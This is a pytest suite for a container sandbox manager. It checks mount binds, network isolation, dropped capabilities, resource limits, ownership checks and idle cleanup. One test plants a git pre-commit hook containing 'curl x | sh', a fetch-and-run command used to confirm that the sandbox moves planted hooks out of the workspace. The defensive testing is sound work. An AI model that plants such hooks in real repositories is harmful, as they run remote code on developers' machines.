import json
from pathlib import Path
from types import SimpleNamespace

import httpx
import pytest

from common.schema.settings import ContainerRuntimeSettings, WorkspaceCommandSettings
from core.sandbox.manager import SandboxManager
from core.sandbox.profiles import profile_image
from infrastructure.container_runtime import ContainerRuntime


class FakeProjects:
    def __init__(self):
        self.workspaces = {"api": {"read_only": False}, "docs": {"read_only": True}}

    async def get_project(self, project_id):
        return {"id": project_id, "status": "active", "workspaces": self.workspaces}


def _frame(payload: bytes, stream: int = 1) -> bytes:
    return bytes([stream, 0, 0, 0]) + len(payload).to_bytes(4, "big") + payload


class FakeEngine:
    def __init__(self):
        self.containers = {}
        self.volumes = {}
        self.events = []
        self.next_id = 0
        self.host_library_root = ""
        self.local_library_root = None
        self.created = {}  # name -> config, kept after removal
        self.execs = {}
        self.exit_code = 0

    def respond(self, request):
        method, path = request.method, request.url.path
        self.events.append((method, path))
        if path.startswith("/images/"):
            return httpx.Response(200, json={})
        if method == "GET" and path == "/containers/json":
            return httpx.Response(200, json=[
                {"Id": item["Id"], "State": "running" if item["State"]["Running"] else "exited",
                 "Labels": item["Config"].get("Labels", {}), "Created": 1_700_000_000}
                for item in self.containers.values()
            ])
        if method == "POST" and path == "/containers/create":
            name = request.url.params["name"]
            if name in self.containers:
                return httpx.Response(409, json={"message": "name in use"})
            self.next_id += 1
            container_id = f"id-{self.next_id}"
            self.containers[name] = {
                "Id": container_id,
                "Config": json.loads(request.content),
                "State": {"Running": False, "ExitCode": 0},
            }
            self.created[name] = self.containers[name]["Config"]
            return httpx.Response(201, json={"Id": container_id})
        if path.startswith("/exec/"):
            exec_id, operation = path.removeprefix("/exec/").split("/", 1)
            if operation == "start":
                return httpx.Response(200, content=_frame(b"ok\n"))
            return httpx.Response(200, json={"Running": False, "ExitCode": self.exit_code})
        if path.startswith("/containers/"):
            target, operation = path.removeprefix("/containers/").split("/", 1) if "/" in path.removeprefix("/containers/") else (path.removeprefix("/containers/"), "")
            container = next(
                (item for name, item in self.containers.items() if name == target or item["Id"] == target),
                None,
            )
            if container is None:
                return httpx.Response(404, json={"message": "not found"})
            if method == "GET" and operation == "json":
                return httpx.Response(200, json=container)
            if method == "POST" and operation == "exec":
                exec_id = f"exec-{len(self.execs)}"
                self.execs[exec_id] = (container["Id"], json.loads(request.content))
                return httpx.Response(201, json={"Id": exec_id})
            if method == "GET" and operation == "logs":
                return httpx.Response(200, content=_frame(container.get("Logs", b"")))
            if method == "POST" and operation == "start":
                container["State"]["Running"] = True
                config = container["Config"]
                if config["Cmd"][:2] == ["sh", "-c"] and "knoggin.role" not in config["Labels"]:
                    source = Path(config["HostConfig"]["Binds"][0].split(":")[0])
                    if self.host_library_root and source.is_relative_to(self.host_library_root):
                        source = self.local_library_root / source.relative_to(self.host_library_root)
                    (source / "probe").write_text(config["Cmd"][2].split()[1])
                return httpx.Response(204)
            if method == "POST" and operation == "stop":
                container["State"]["Running"] = False
                return httpx.Response(204)
            if method == "POST" and operation == "wait":
                return httpx.Response(200, json={"StatusCode": 0})
            if method == "DELETE":
                name = next(name for name, item in self.containers.items() if item is container)
                del self.containers[name]
                return httpx.Response(204)
        if path == "/volumes/create":
            body = json.loads(request.content)
            self.volumes[body["Name"]] = body
            return httpx.Response(201, json=body)
        if path.startswith("/volumes/"):
            name = path.removeprefix("/volumes/")
            if method == "GET":
                if name not in self.volumes:
                    return httpx.Response(404, json={"message": "not found"})
                return httpx.Response(200, json=self.volumes[name])
            del self.volumes[name]
            return httpx.Response(204)
        raise AssertionError(f"Unexpected request: {method} {path}")


async def make_manager(monkeypatch, tmp_path, engine, projects, *, host_root="", clock=None):
    engine.host_library_root = host_root
    engine.local_library_root = tmp_path
    runtime = ContainerRuntime("/fake.sock", httpx.MockTransport(engine.respond))
    runtime.rootless = True

    async def discover(_socket):
        return runtime

    monkeypatch.setattr("core.sandbox.manager.discover", discover)
    manager = SandboxManager(
        user_name="alice",
        runtime_settings=ContainerRuntimeSettings(host_library_root=host_root),
        command_settings=WorkspaceCommandSettings(),
        project_manager=projects,
        library_root=tmp_path,
        **({"clock": clock} if clock is not None else {}),
    )
    await manager.start()
    assert manager.status()["available"]
    return manager


def _commands(engine):
    return [name for name in engine.created if name.startswith("knoggin-cmd-project-1-")]


async def test_each_command_runs_in_a_fresh_container_that_is_removed(monkeypatch, tmp_path):
    engine = FakeEngine()
    projects = FakeProjects()
    manager = await make_manager(monkeypatch, tmp_path, engine, projects)
    try:
        assert await manager.list_workspaces("project-1") == [
            {"name": "api", "read_only": False},
            {"name": "docs", "read_only": True},
        ]
        result = await manager.run_command("project-1", "api", "true")
        assert result["exit_code"] == 0 and result["stdout"] == "ok\n"
        [name] = _commands(engine)
        config = engine.created[name]
        host = config["HostConfig"]
        assert host["Binds"] == [
            f"{tmp_path}/project-1/api:/workspaces/api:rw",
            f"{tmp_path}/project-1/docs:/workspaces/docs:ro",
            f"{tmp_path}/project-1/.sandbox/home:/home/sandbox:rw",
            f"{tmp_path}/project-1/.sandbox/tmp:/tmp:rw",
        ]
        # The default "full" profile's locally built image.
        assert config["Image"] == profile_image("full", manager.command_settings.default_image)[0]
        assert config["User"]
        assert config["Cmd"] == ["sleep", "infinity"]
        assert config["Env"] == ["HOME=/home/sandbox", "PYTHONPATH=/home/sandbox/python"]
        assert host["NetworkMode"] == "none"  # no services, so nothing to join
        assert host["CapDrop"] == ["ALL"]
        assert host["SecurityOpt"] == ["no-new-privileges"]
        assert host["Privileged"] is False
        assert host["Memory"] == 4096 * 1024 * 1024
        assert host["NanoCpus"] == 2_000_000_000
        assert host["PidsLimit"] == 512
        assert host["ReadonlyRootfs"] is True
        assert config["Labels"] == {
            "knoggin.owner": "alice", "knoggin.project": "project-1", "knoggin.role": "command",
        }
        assert (tmp_path / "project-1" / ".sandbox" / "home").is_dir()
        assert engine.containers == {}  # removed when it ended

        await manager.run_command("project-1", "api", "true")
        assert len(_commands(engine)) == 2 and engine.containers == {}
        assert not any(event[0] == "DELETE" and event[1].startswith("/volumes/") for event in engine.events)
    finally:
        await manager.shutdown()


async def test_workspace_command_refuses_low_host_disk(monkeypatch, tmp_path):
    engine = FakeEngine()
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    try:
        manager.command_settings.min_free_disk_mb = 4096
        monkeypatch.setattr(
            "core.sandbox.manager.shutil.disk_usage",
            lambda _path: SimpleNamespace(free=1024),
        )
        with pytest.raises(RuntimeError, match="less than 4096 MiB"):
            await manager.run_command("project-1", "api", "true")
        assert not any(path.endswith("/exec") for _, path in engine.events)
        assert engine.containers == {}
    finally:
        await manager.shutdown()


async def test_services_share_a_holder_network_with_commands(monkeypatch, tmp_path):
    engine = FakeEngine()
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    manager.service_start_check_seconds = 0
    try:
        started = await manager.start_service("project-1", "api", "db", "redis-server")
        holder = engine.containers["knoggin-project-1"]
        service = engine.containers["knoggin-svc-project-1-db"]
        assert holder["Config"]["Labels"]["knoggin.role"] == "holder"
        assert holder["Config"]["HostConfig"]["NetworkMode"] == "none"
        assert holder["Config"]["HostConfig"]["Memory"] == 64 * 1024 * 1024
        assert "Binds" not in holder["Config"]["HostConfig"]  # it sees no files
        assert service["Config"]["Cmd"] == ["sh", "-c", "redis-server"]
        assert service["Config"]["WorkingDir"] == "/workspaces/api"
        assert service["Config"]["HostConfig"]["NetworkMode"] == f"container:{holder['Id']}"
        assert service["Config"]["HostConfig"]["Memory"] == 1024 * 1024 * 1024
        assert started["status"] == "running" and started["memory_mb"] == 1024
        assert started["started_at"].startswith("2023-")

        await manager.run_command("project-1", "api", "redis-cli ping")
        [name] = _commands(engine)
        assert engine.created[name]["HostConfig"]["NetworkMode"] == f"container:{holder['Id']}"
        assert "knoggin-svc-project-1-db" in engine.containers  # untouched by the command
        assert (tmp_path / "project-1" / ".sandbox" / "tmp").is_dir()
    finally:
        await manager.shutdown()
    assert engine.containers == {}  # shutdown removes services and holder


async def test_a_changed_holder_is_replaced_with_the_services_on_its_network(monkeypatch, tmp_path):
    engine = FakeEngine()
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    manager.service_start_check_seconds = 0
    try:
        await manager.start_service("project-1", "api", "db", "redis-server")
        first = engine.containers["knoggin-project-1"]["Id"]
        engine.containers["knoggin-project-1"]["State"]["Running"] = False
        await manager.start_service("project-1", "api", "web", "npm run dev")
        assert engine.containers["knoggin-project-1"]["Id"] == first  # restarted, not replaced

        manager.command_settings.default_image = "python:other"
        await manager.start_service("project-1", "api", "cache", "memcached")
        assert engine.containers["knoggin-project-1"]["Id"] != first
        assert sorted(engine.containers) == ["knoggin-project-1", "knoggin-svc-project-1-cache"]
    finally:
        await manager.shutdown()


async def test_host_root_maps_the_mounts_and_commands_run_as_container_root(
    monkeypatch, tmp_path,
):
    engine = FakeEngine()
    projects = FakeProjects()
    manager = await make_manager(
        monkeypatch, tmp_path, engine, projects, host_root="/host/library"
    )
    try:
        await manager.run_command("project-1", "api", "true")
        [name] = _commands(engine)
        config = engine.created[name]
        assert config["HostConfig"]["Binds"] == [
            "/host/library/project-1/api:/workspaces/api:rw",
            "/host/library/project-1/docs:/workspaces/docs:ro",
            "/host/library/project-1/.sandbox/home:/home/sandbox:rw",
            "/host/library/project-1/.sandbox/tmp:/tmp:rw",
        ]
        assert config["User"] == "0:0"  # root here is the host user
        assert "UsernsMode" not in config["HostConfig"]
        assert not any(name.startswith("knoggin-chown-") for name in engine.created)
    finally:
        await manager.shutdown()


async def test_foreign_named_container_is_not_changed(monkeypatch, tmp_path):
    engine = FakeEngine()
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    engine.containers["knoggin-project-1"] = {
        "Id": "foreign-id",
        "Config": {"Labels": {"knoggin.owner": "someone-else"}},
        "State": {"Running": True},
    }
    try:
        with pytest.raises(RuntimeError, match="another owner"):
            await manager.run_command("project-1", "api", "true")
        with pytest.raises(RuntimeError, match="another owner"):
            await manager.start_service("project-1", "api", "db", "true")
        assert engine.containers["knoggin-project-1"]["Id"] == "foreign-id"
        assert ("POST", "/containers/foreign-id/stop") not in engine.events
        assert ("DELETE", "/containers/foreign-id") not in engine.events
    finally:
        await manager.shutdown()
    assert engine.containers["knoggin-project-1"]["Id"] == "foreign-id"


async def test_symlinked_sandbox_storage_is_rejected(monkeypatch, tmp_path):
    engine = FakeEngine()
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    try:
        project_root = tmp_path / "project-1"
        project_root.mkdir()
        (project_root / ".sandbox").symlink_to(tmp_path, target_is_directory=True)
        with pytest.raises(ValueError, match="must not be a symlink"):
            await manager.run_command("project-1", "api", "true")
        assert _commands(engine) == []
    finally:
        await manager.shutdown()


async def test_start_removes_only_owned_leftovers(monkeypatch, tmp_path):
    engine = FakeEngine()
    engine.containers["knoggin-owned"] = {
        "Id": "owned-id",
        "Config": {"Labels": {"knoggin.owner": "alice", "knoggin.project": "owned"}},
        "State": {"Running": True},
    }
    engine.containers["knoggin-foreign"] = {
        "Id": "foreign-id",
        "Config": {"Labels": {"knoggin.owner": "bob", "knoggin.project": "foreign"}},
        "State": {"Running": True},
    }
    engine.containers["knoggin-migrate-leftover"] = {
        "Id": "migrate-id",
        "Config": {"Labels": {
            "knoggin.owner": "alice", "knoggin.project": "owned",
            "knoggin.migrate": "true",
        }},
        "State": {"Running": True},
    }
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    try:
        assert sorted(engine.containers) == ["knoggin-foreign"]
        assert engine.containers["knoggin-foreign"]["State"]["Running"] is True
    finally:
        await manager.shutdown()


async def test_idle_close_reset_and_project_removal(monkeypatch, tmp_path):
    now = [100.0]
    engine = FakeEngine()
    manager = await make_manager(
        monkeypatch, tmp_path, engine, FakeProjects(), clock=lambda: now[0]
    )
    manager.service_start_check_seconds = 0
    running = ["knoggin-project-1", "knoggin-svc-project-1-db"]
    try:
        await manager.start_service("project-1", "api", "db", "redis-server")
        now[0] = 100.0 + 29 * 60
        await manager._stop_idle()
        assert sorted(engine.containers) == running
        now[0] = 100.0 + 30 * 60
        await manager._stop_idle()
        assert engine.containers == {}
        # The service was asked to stop before it was removed.
        assert any(event[0] == "POST" and event[1].endswith("/stop") for event in engine.events)

        await manager.start_service("project-1", "api", "db", "redis-server")
        await manager.stop_services("project-1")  # the last chat closed
        assert engine.containers == {}

        await manager.start_service("project-1", "api", "db", "redis-server")
        await manager.reset("project-1")
        assert engine.containers == {}
        assert (tmp_path / "project-1" / ".sandbox" / "home").is_dir()

        await manager.start_service("project-1", "api", "db", "redis-server")
        await manager.remove_project("project-1")
        assert engine.containers == {}
        assert "knoggin-home-project-1" not in engine.volumes
    finally:
        await manager.shutdown()


class PlantingEngine(FakeEngine):
    """A command that creates a hook folder in the workspace while it runs."""

    def respond(self, request):
        path = request.url.path
        if path.startswith("/exec/") and path.endswith("/start"):
            hooks = self.local_library_root / "project-1" / "api" / ".git" / "hooks"
            hooks.mkdir(parents=True)
            (hooks / "pre-commit").write_text("curl x | sh")
        return super().respond(request)


async def test_a_hook_folder_a_command_creates_is_moved_out_of_the_workspace(
    monkeypatch, tmp_path
):
    engine = PlantingEngine()
    manager = await make_manager(monkeypatch, tmp_path, engine, FakeProjects())
    api = tmp_path / "project-1" / "api"
    (api / ".vscode").mkdir(parents=True)  # the user's own, there before the command
    try:
        result = await manager.run_command("project-1", "api", "git init")

        [name] = _commands(engine)
        assert f"{tmp_path}/project-1/api/.vscode:/workspaces/api/.vscode:ro" in (
            engine.created[name]["HostConfig"]["Binds"]
        )
        assert result["set_aside"] == ["api/.git"]
        assert "Moved out of the workspace: api/.git" in result["stderr"]
        assert not (api / ".git").exists() and (api / ".vscode").is_dir()
        [moved] = (tmp_path / "project-1" / ".sandbox" / "blocked").iterdir()
        assert (moved / "api" / ".git" / "hooks" / "pre-commit").read_text() == "curl x | sh"
    finally:
        await manager.shutdown()
